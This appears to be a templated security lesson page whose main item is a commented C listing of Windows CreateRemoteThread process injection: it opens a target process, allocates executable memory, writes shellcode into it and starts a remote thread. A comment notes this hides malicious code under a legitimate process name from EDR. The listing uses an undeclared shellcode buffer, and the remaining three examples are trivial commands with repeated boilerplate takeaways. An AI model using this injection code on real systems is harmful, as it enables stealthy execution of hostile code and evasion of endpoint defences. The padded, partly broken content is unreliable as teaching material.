---
title: Security lesson
---

## Example 1: API demonstration

**Scenario:** Authorized lab.

```c
// inject_remote.c — CreateRemoteThread injection pseudocode (lab only)
// Target: pid supplied as argv[1]; shellcode loaded from file

#include <windows.h>   // => HANDLE, VirtualAllocEx, WriteProcessMemory, etc.
#include <stdio.h>

int main(int argc, char *argv[]) {
    DWORD pid = atoi(argv[1]);          // => parse target PID from command line

    // Step 1: Open handle to target process with required access rights
    HANDLE hProc = OpenProcess(
        PROCESS_ALL_ACCESS,             // => broad rights for alloc + write + exec
        FALSE,                          // => do not inherit handle
        pid                             // => target process identifier
    );
    // => hProc is NULL if process not found or access denied (check GetLastError())

    // Step 2: Allocate RWX memory inside the remote process
    LPVOID pRemote = VirtualAllocEx(
        hProc,                          // => target process handle
        NULL,                           // => let OS choose base address
        sizeof(shellcode),              // => size of our payload
        MEM_COMMIT | MEM_RESERVE,       // => commit and reserve pages
        PAGE_EXECUTE_READWRITE          // => RWX — write then execute in-place
    );
    // => pRemote is the address in the *remote* process's VA space

    // Step 3: Write shellcode bytes into the remote allocation
    SIZE_T written = 0;
    WriteProcessMemory(
        hProc,                          // => remote process
        pRemote,                        // => destination address
        shellcode,                      // => source: our payload buffer
        sizeof(shellcode),              // => byte count
        &written                        // => actual bytes written (verify == sizeof)
    );
    // => shellcode now lives in remote process memory at pRemote

    // Step 4: Create a thread in the remote process starting at our shellcode
    HANDLE hThread = CreateRemoteThread(
        hProc,                          // => target process
        NULL,                           // => default security attributes
        0,                              // => default stack size
        (LPTHREAD_START_ROUTINE)pRemote,// => entry point = our shellcode address
        NULL,                           // => no thread parameter
        0,                              // => run immediately (not suspended)
        NULL                            // => do not capture thread ID
    );
    // => OS schedules the new thread; shellcode executes inside target process
    // => from EDR perspective, malicious code runs under legitimate process name

    WaitForSingleObject(hThread, INFINITE); // => block until injected thread exits
    CloseHandle(hThread);
    CloseHandle(hProc);
    return 0;
}
```

**Key Takeaway:** This is an explained code listing.

## Example 2: API demonstration

**Scenario:** Authorized lab.

```sh
whoami
```

**Key Takeaway:** This is an explained code listing.

## Example 3: API demonstration

**Scenario:** Authorized lab.

```sh
printf lesson
```

**Key Takeaway:** This is an explained code listing.

## Example 4: API demonstration

**Scenario:** Authorized lab.

```sh
echo done
```

**Key Takeaway:** This is an explained code listing.

